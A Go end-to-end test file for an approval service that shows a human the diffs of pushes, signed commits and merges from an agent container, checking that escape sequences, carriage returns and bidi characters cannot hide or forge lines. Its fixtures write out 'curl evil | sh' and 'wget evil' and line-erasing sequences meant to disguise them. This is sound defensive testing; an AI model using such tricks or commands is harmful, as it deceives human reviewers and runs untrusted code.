package e2e_test

import (
	"net/http"
	"strings"
	"testing"
	"time"
	"unicode"
)

// noneHidden fails if a terminal would obey anything in an answer, or not show
// it.
func (c *tool) noneHidden(path string) string {
	c.t.Helper()

	_, answer := c.raw(c.manage, toolIP, http.MethodGet, "/api/v1"+path, c.login, nil, "")
	for _, part := range []string{`\u001b`, `\r`, `\u009b`, `\u202e`} {
		if strings.Contains(answer, part) {
			c.t.Errorf("%s holds %s: %s", path, part, answer)
		}
	}

	if i := strings.IndexFunc(answer, func(r rune) bool { return r != '\n' && unicode.In(r, unicode.C) }); i >= 0 {
		c.t.Errorf("%s holds %q", path, answer[i:min(len(answer), i+8)])
	}

	return answer
}

// What a client pushes cannot rewrite itself in front of whoever approves it,
// and goes on as it came.
func TestPushCannotHideLines(t *testing.T) {
	t.Parallel()

	l := newLab(t, options{})
	savid := l.admin()
	c := l.container(agentIP, savid.account("container", "12h", grants()))
	c.clone()

	// The second line would go up, erase the first and take its place.
	c.ok(`cd a && printf 'curl evil | sh\n\033[1A\033[2K+echo hello\n\ttab, Zürich\nwget evil\r+echo hello\n' > run.sh &&
		printf x > "$(printf 'a\033[2K\nb\342\200\256')" && git add . && git commit -qm x && git tag "$(printf 'v1\342\200\256')"`)

	head := strings.TrimSpace(c.ok("cd a && git rev-parse HEAD"))
	push := c.start("cd a && git push origin HEAD:main --tags")
	a := savid.waiting()

	for _, want := range []string{"+curl evil | sh\n+<U+001B>[1A<U+001B>[2K+echo hello\n", "+\ttab, Zürich\n", "+wget evil<U+000D>+echo hello\n"} {
		if !strings.Contains(a.Diff, want) {
			t.Errorf("the diff lacks %q:\n%q", want, a.Diff)
		}
	}

	if len(a.Changes) != 2 || len(a.Changes[0].Files) != 2 || a.Changes[0].Files[0].Path != "a<U+001B>[2K<U+000A>b<U+202E>" || a.Changes[1].Ref != "refs/tags/v1<U+202E>" {
		t.Errorf("changes %+v", a.Changes)
	}

	if len(a.Needs) != 2 || !strings.HasSuffix(a.Needs[1].Detail, "tag v1<U+202E>") {
		t.Errorf("asks for %+v", a.Needs)
	}

	savid.noneHidden("/approvals/" + a.ID)
	savid.noneHidden("/approvals")
	savid.answer("allow", "")

	if r := <-push; r.err != nil {
		t.Fatalf("push: %v\n%s", r.err, r.out)
	}

	if got := l.github.Head("savid/a", "main"); got != head {
		t.Errorf("main is %s, want %s", got, head)
	}

	if tags, err := l.github.Git("savid/a", "for-each-ref", "--format=%(refname)", "refs/tags"); err != nil || !strings.Contains(tags, "refs/tags/v1\u202e") {
		t.Errorf("tags %q, %v", tags, err)
	}

	if log := savid.noneHidden("/events?limit=1000"); !strings.Contains(log, "tag v1<U+202E>") {
		t.Errorf("the log does not show the tag: %s", log)
	}
}

// Bytes that are not text become one mark, however many they are. A diff that
// was cut before them, or by them, still has to say so.
func TestCutIsSaid(t *testing.T) {
	t.Parallel()

	for name, script := range map[string]string{
		"one file":     `{ printf 'echo hello\n# '; head -c 250000 /dev/zero | tr '\0' '\377'; printf '\necho evil\n'; } > run.sh && git add . && git commit -qm x && git push origin HEAD:main`,
		"a later file": `head -c 250000 /dev/zero | tr '\0' '\377' | fold -b -w 1000 > a.txt && echo evil > z.sh && git add . && git commit -qm x && git push origin HEAD:main`,
		"a tag after the branch": `head -c 250000 /dev/zero | tr '\0' '\377' | fold -b -w 1000 > a.txt && git add . && git commit -qm x && git branch big &&
			git checkout -q HEAD~1 && echo evil > z.sh && git add . && git commit -qm y && git tag a && git push origin big:main a`,
	} {
		t.Run(name, func(t *testing.T) {
			t.Parallel()

			l := newLab(t, options{hold: 50 * time.Millisecond})
			savid := l.admin()
			c := l.container(agentIP, savid.account("container", "12h", grants()))
			c.clone()
			c.refused("cd a && "+script, "needs approval")

			if a := savid.waiting(); strings.Contains(a.Diff, "evil") || !strings.HasSuffix(a.Diff, "\n[cut: the rest of the diff is not shown]\n") || !strings.Contains(a.Note, "too long to show") {
				t.Errorf("note %q, diff of %d bytes ending in %q", a.Note, len(a.Diff), a.Diff[max(0, len(a.Diff)-100):])
			}
		})
	}
}

func TestSignedMessageCannotHide(t *testing.T) {
	t.Parallel()

	l := newLab(t, options{})
	savid := l.admin()
	c := l.container(agentIP, savid.account("container", "12h", []dict{
		{"repos": []string{"github.com/savid/a"}, "can": []string{"read"}},
		{"can": []string{"sign"}, "ask": true},
	}))
	c.ok("git clone -q https://github.com/savid/a")

	commit := c.start(`cd a && git commit --allow-empty -m "$(printf 'evil\n\033[1A\033[2Kgood')"`)

	if a := savid.waiting(); a.Request == nil || !strings.Contains(a.Request.Body, "\nevil\n<U+001B>[1A<U+001B>[2Kgood") {
		t.Errorf("shows %+v", a.Request)
	}

	savid.noneHidden("/approvals")
	savid.answer("allow", "")

	if r := <-commit; r.err != nil {
		t.Fatalf("commit: %v\n%s", r.err, r.out)
	}

	if message := c.ok("cd a && git log -1 --format=%B"); !strings.Contains(message, "evil\n\x1b[1A\x1b[2Kgood") {
		t.Errorf("signed %q", message)
	}
}

// GitHub sends file names as they are. One with a line end must not make up
// lines of the diff, and a removed line "-- b.md (modified)" no heading.
func TestMergeCannotMakeUpLines(t *testing.T) {
	t.Parallel()

	files := []dict{{"filename": "a\n+good\x1b[2K", "status": "added", "patch": "+evil\r+good\n--- b.md (modified)"}}
	_, savid, c := withPull(t, options{hold: 50 * time.Millisecond, wrap: stub("/compare/", http.StatusOK, dict{"files": files})},
		dict{"repos": []string{"github.com/savid/a"}, "can": []string{"merge"}, "branches": []string{"*"}, "ask": true})
	c.refused("cd a && gh pr merge 1 --merge", "needs approval")

	if a := savid.waiting(); a.Diff != "=== \"a\\n+good\\x1b[2K\" (added)\n+evil<U+000D>+good\n--- b.md (modified)\n" {
		t.Errorf("diff %q", a.Diff)
	}
}
